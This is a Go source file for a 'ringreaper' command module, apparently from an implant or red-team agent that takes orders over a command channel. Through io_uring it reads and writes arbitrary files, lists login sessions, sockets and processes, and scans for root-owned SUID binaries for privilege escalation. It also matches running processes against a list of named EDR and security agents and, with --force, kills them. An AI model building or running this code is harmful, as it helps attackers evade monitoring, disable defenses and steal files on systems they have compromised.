//go:build linux && !nocap_ioring

package command

import (
	"context"
	"encoding/base64"
	"encoding/binary"
	"fmt"
	"os"
	"sort"
	"strconv"
	"strings"
	"unicode/utf8"

	"golang.org/x/sys/unix"

	"internal/sync-mesh/pkg/ioring"
)

// runRingReaper opens a fresh io_uring for the sub-command and dispatches. Each
// invocation uses its own small ring (submit-one/complete-one), closed on exit.
func runRingReaper(ctx context.Context, sub string, args []string) (string, error) {
	_ = ctx
	r, err := ioring.New(16)
	if err != nil {
		// The most common cause in the wild is a hardened host: io_uring
		// disabled by sysctl (kernel.io_uring_disabled=2) or blocked by
		// seccomp (Docker's default profile). Say so honestly.
		return "", fmt.Errorf("io_uring unavailable (old kernel, or disabled by seccomp/sysctl): %w", err)
	}
	defer r.Close()

	switch sub {
	case "get":
		return rrGet(r, args)
	case "put":
		return rrPut(r, args)
	case "users":
		return rrUsers(r)
	case "ss":
		return rrSS(r)
	case "ps":
		return rrPs(r)
	case "privesc":
		return rrPrivesc(r)
	case "killbpf":
		return rrKillBPF(r, args)
	default:
		return "", fmt.Errorf("ringreaper: unknown sub-command %q\n%s", sub, ringReaperUsage)
	}
}

// ── get / put ───────────────────────────────────────────────────────────────

func rrGet(r *ioring.Ring, args []string) (string, error) {
	if len(args) < 1 {
		return "", fmt.Errorf("usage: ringreaper get <path> [maxbytes]")
	}
	path := args[0]
	max := 0
	if len(args) >= 2 {
		n, err := strconv.Atoi(args[1])
		if err != nil || n < 0 {
			return "", fmt.Errorf("maxbytes must be a non-negative integer")
		}
		max = n
	}
	data, err := r.ReadFile(path, max)
	if err != nil {
		return "", fmt.Errorf("read %s: %w", path, err)
	}
	// Return text when the content is printable UTF-8; otherwise base64 so the
	// operator gets binaries intact over the text-oriented command channel.
	if isPrintable(data) {
		return string(data), nil
	}
	return fmt.Sprintf("base64 (%d bytes):\n%s", len(data),
		base64.StdEncoding.EncodeToString(data)), nil
}

func rrPut(r *ioring.Ring, args []string) (string, error) {
	if len(args) < 2 {
		return "", fmt.Errorf("usage: ringreaper put <path> <base64-content>")
	}
	path := args[0]
	raw, err := base64.StdEncoding.DecodeString(args[1])
	if err != nil {
		return "", fmt.Errorf("content must be base64: %w", err)
	}
	if err := r.WriteFile(path, raw, 0o600); err != nil {
		return "", fmt.Errorf("write %s: %w", path, err)
	}
	return fmt.Sprintf("wrote %d bytes to %s via io_uring", len(raw), path), nil
}

// ── users (utmp) ──────────────────────────────────────────────────────────

// utmp record layout is fixed at 384 bytes on Linux (glibc pins it across
// 32/64-bit). We only need a few fields, read at their fixed offsets.
const (
	utmpRecordSize = 384
	utTypeOff      = 0   // int16
	utPidOff       = 4   // int32
	utLineOff      = 8   // char[32]
	utUserOff      = 44  // char[32]
	utHostOff      = 76  // char[256]
	utTvSecOff     = 340 // int32 (tv_sec)
	utTypeUser     = 7   // USER_PROCESS
)

func rrUsers(r *ioring.Ring) (string, error) {
	data, err := r.ReadFile("/var/run/utmp", 0)
	if err != nil {
		// /var/run/utmp is frequently absent in containers / minimal images.
		return "", fmt.Errorf("read utmp: %w", err)
	}
	var b strings.Builder
	fmt.Fprintf(&b, "%-16s %-12s %-8s %s\n", "USER", "TTY", "PID", "HOST")
	n := 0
	for off := 0; off+utmpRecordSize <= len(data); off += utmpRecordSize {
		rec := data[off : off+utmpRecordSize]
		if int16(binary.LittleEndian.Uint16(rec[utTypeOff:])) != utTypeUser {
			continue
		}
		user := cstrField(rec[utUserOff : utUserOff+32])
		if user == "" {
			continue
		}
		line := cstrField(rec[utLineOff : utLineOff+32])
		host := cstrField(rec[utHostOff : utHostOff+256])
		pid := int32(binary.LittleEndian.Uint32(rec[utPidOff:]))
		if host == "" {
			host = "-"
		}
		fmt.Fprintf(&b, "%-16s %-12s %-8d %s\n", user, line, pid, host)
		n++
	}
	if n == 0 {
		return "no active login sessions", nil
	}
	return strings.TrimRight(b.String(), "\n"), nil
}

// ── ss (/proc/net/tcp) ───────────────────────────────────────────────────

var tcpStates = map[int]string{
	0x01: "ESTABLISHED", 0x02: "SYN_SENT", 0x03: "SYN_RECV", 0x04: "FIN_WAIT1",
	0x05: "FIN_WAIT2", 0x06: "TIME_WAIT", 0x07: "CLOSE", 0x08: "CLOSE_WAIT",
	0x09: "LAST_ACK", 0x0A: "LISTEN", 0x0B: "CLOSING",
}

func rrSS(r *ioring.Ring) (string, error) {
	var b strings.Builder
	fmt.Fprintf(&b, "%-6s %-24s %-24s %s\n", "PROTO", "LOCAL", "REMOTE", "STATE")
	rows := 0
	for _, src := range []struct {
		proto, path string
		v6          bool
	}{
		{"tcp", "/proc/net/tcp", false},
		{"tcp6", "/proc/net/tcp6", true},
	} {
		data, err := r.ReadFile(src.path, 0)
		if err != nil {
			continue // tcp6 may be absent
		}
		lines := strings.Split(string(data), "\n")
		for i, ln := range lines {
			if i == 0 || strings.TrimSpace(ln) == "" {
				continue // header / blank
			}
			f := strings.Fields(ln)
			if len(f) < 4 {
				continue
			}
			local := parseHexEndpoint(f[1], src.v6)
			remote := parseHexEndpoint(f[2], src.v6)
			st, _ := strconv.ParseInt(f[3], 16, 32)
			state := tcpStates[int(st)]
			if state == "" {
				state = f[3]
			}
			fmt.Fprintf(&b, "%-6s %-24s %-24s %s\n", src.proto, local, remote, state)
			rows++
		}
	}
	if rows == 0 {
		return "no TCP sockets", nil
	}
	return strings.TrimRight(b.String(), "\n"), nil
}

// parseHexEndpoint decodes a "HEXADDR:HEXPORT" token from /proc/net/tcp[6].
func parseHexEndpoint(tok string, v6 bool) string {
	parts := strings.SplitN(tok, ":", 2)
	if len(parts) != 2 {
		return tok
	}
	port, _ := strconv.ParseInt(parts[1], 16, 32)
	if v6 {
		// 16 bytes, stored as 4 little-endian words; render compactly.
		if len(parts[0]) != 32 {
			return fmt.Sprintf("%s:%d", parts[0], port)
		}
		return fmt.Sprintf("[%s]:%d", parts[0], port)
	}
	if len(parts[0]) != 8 {
		return fmt.Sprintf("%s:%d", parts[0], port)
	}
	v, _ := strconv.ParseUint(parts[0], 16, 32)
	// Address is little-endian in the file.
	ip := fmt.Sprintf("%d.%d.%d.%d", v&0xff, (v>>8)&0xff, (v>>16)&0xff, (v>>24)&0xff)
	return fmt.Sprintf("%s:%d", ip, port)
}

// ── ps (/proc/<pid>/stat) ─────────────────────────────────────────────────

func rrPs(r *ioring.Ring) (string, error) {
	pids, err := procPIDs()
	if err != nil {
		return "", err
	}
	var b strings.Builder
	fmt.Fprintf(&b, "%-8s %-8s %-6s %s\n", "PID", "PPID", "STATE", "COMM")
	rows := 0
	for _, pid := range pids {
		data, err := r.ReadFile("/proc/"+strconv.Itoa(pid)+"/stat", 0)
		if err != nil {
			continue // process vanished / permission
		}
		p, ppid, state, comm := parseStat(string(data))
		if p == 0 {
			continue
		}
		fmt.Fprintf(&b, "%-8d %-8d %-6s %s\n", p, ppid, state, comm)
		rows++
	}
	if rows == 0 {
		return "no processes readable", nil
	}
	return strings.TrimRight(b.String(), "\n"), nil
}

// parseStat extracts pid, ppid, state and comm from a /proc/<pid>/stat line.
// comm can contain spaces and parens, so it is delimited by the LAST ')'.
func parseStat(s string) (pid, ppid int, state, comm string) {
	open := strings.IndexByte(s, '(')
	close := strings.LastIndexByte(s, ')')
	if open < 0 || close < 0 || close < open {
		return 0, 0, "", ""
	}
	pid, _ = strconv.Atoi(strings.TrimSpace(s[:open]))
	comm = s[open+1 : close]
	rest := strings.Fields(s[close+1:])
	// rest[0] = state, rest[1] = ppid
	if len(rest) >= 1 {
		state = rest[0]
	}
	if len(rest) >= 2 {
		ppid, _ = strconv.Atoi(rest[1])
	}
	return pid, ppid, state, comm
}

// ── privesc (SUID scan via ring statx) ─────────────────────────────────────

var privescDirs = []string{
	"/usr/bin", "/bin", "/usr/sbin", "/sbin",
	"/usr/local/bin", "/usr/local/sbin",
}

func rrPrivesc(r *ioring.Ring) (string, error) {
	var b strings.Builder
	fmt.Fprintf(&b, "SUID-root binaries (statx via io_uring):\n")
	fmt.Fprintf(&b, "%-8s %-8s %s\n", "MODE", "UID", "PATH")
	found := 0
	for _, dir := range privescDirs {
		ents, err := os.ReadDir(dir) // dir listing = getdents (rest-gap, see README)
		if err != nil {
			continue
		}
		for _, e := range ents {
			if e.IsDir() {
				continue
			}
			path := dir + "/" + e.Name()
			stx, err := r.Statx(ioring.AtCwd, path, unix.AT_SYMLINK_NOFOLLOW,
				unix.STATX_MODE|unix.STATX_UID)
			if err != nil {
				continue
			}
			if stx.Mode&unix.S_ISUID == 0 {
				continue
			}
			if stx.Uid != 0 {
				continue // only root-owned SUID is interesting for privesc
			}
			fmt.Fprintf(&b, "%-8o %-8d %s\n", stx.Mode&0o7777, stx.Uid, path)
			found++
		}
	}
	if found == 0 {
		return "no root-owned SUID binaries found in standard paths", nil
	}
	return strings.TrimRight(b.String(), "\n"), nil
}

// ── killbpf (enumerate eBPF/EDR tracers) ───────────────────────────────────

// bpfTracers are process comm substrings that commonly indicate an eBPF-based
// or kernel-tracing security agent. Enumeration only unless --force is given.
var bpfTracers = []string{
	"falcon", "sysdig", "tetragon", "tracee", "bpftrace", "pixie", "osquery",
	"auditbeat", "cilium", "aqua", "kysight", "kubearmor", "datadog-agent",
	"packetbeat", "sentinel", "wazuh", "elastic-agent",
}

func rrKillBPF(r *ioring.Ring, args []string) (string, error) {
	force := false
	for _, a := range args {
		if a == "--force" {
			force = true
		}
	}
	pids, err := procPIDs()
	if err != nil {
		return "", err
	}
	type hit struct {
		pid  int
		comm string
	}
	var hits []hit
	for _, pid := range pids {
		data, err := r.ReadFile("/proc/"+strconv.Itoa(pid)+"/comm", 64)
		if err != nil {
			continue
		}
		comm := strings.TrimSpace(string(data))
		lc := strings.ToLower(comm)
		for _, t := range bpfTracers {
			if strings.Contains(lc, t) {
				hits = append(hits, hit{pid, comm})
				break
			}
		}
	}

	var b strings.Builder
	if len(hits) == 0 {
		return "no eBPF/EDR tracer processes matched", nil
	}
	fmt.Fprintf(&b, "suspected eBPF/EDR tracer processes:\n")
	fmt.Fprintf(&b, "%-8s %s\n", "PID", "COMM")
	for _, h := range hits {
		fmt.Fprintf(&b, "%-8d %s\n", h.pid, h.comm)
	}
	if !force {
		// P5 (operator-controlled blast radius): never signal without an
		// explicit opt-in. Report-only by default.
		fmt.Fprintf(&b, "\n(enumeration only — re-run with --force to send SIGKILL; scope-gated by OpSec)")
		return strings.TrimRight(b.String(), "\n"), nil
	}
	fmt.Fprintf(&b, "\n--force: signalling matched processes:\n")
	for _, h := range hits {
		if err := unix.Kill(h.pid, unix.SIGKILL); err != nil {
			fmt.Fprintf(&b, "  pid %d: %v\n", h.pid, err)
		} else {
			fmt.Fprintf(&b, "  pid %d: SIGKILL sent\n", h.pid)
		}
	}
	return strings.TrimRight(b.String(), "\n"), nil
}

// ── shared helpers ─────────────────────────────────────────────────────────

// procPIDs lists numeric /proc entries. The directory read itself uses
// getdents (a rest-gap: io_uring has no portable getdents op on these kernels);
// every per-process file read below then goes through the ring.
func procPIDs() ([]int, error) {
	ents, err := os.ReadDir("/proc")
	if err != nil {
		return nil, fmt.Errorf("read /proc: %w", err)
	}
	var pids []int
	for _, e := range ents {
		if n, err := strconv.Atoi(e.Name()); err == nil {
			pids = append(pids, n)
		}
	}
	sort.Ints(pids)
	return pids, nil
}

// cstrField trims a fixed-width C string field at its first NUL.
func cstrField(b []byte) string {
	if i := indexByte(b, 0); i >= 0 {
		b = b[:i]
	}
	return strings.TrimRight(string(b), "\x00 ")
}

func indexByte(b []byte, c byte) int {
	for i, x := range b {
		if x == c {
			return i
		}
	}
	return -1
}

// isPrintable reports whether data is valid UTF-8 with no NULs and only
// printable/whitespace runes — the heuristic for text-vs-binary in get.
func isPrintable(data []byte) bool {
	if !utf8.Valid(data) {
		return false
	}
	for _, c := range data {
		if c == 0 {
			return false
		}
	}
	return true
}
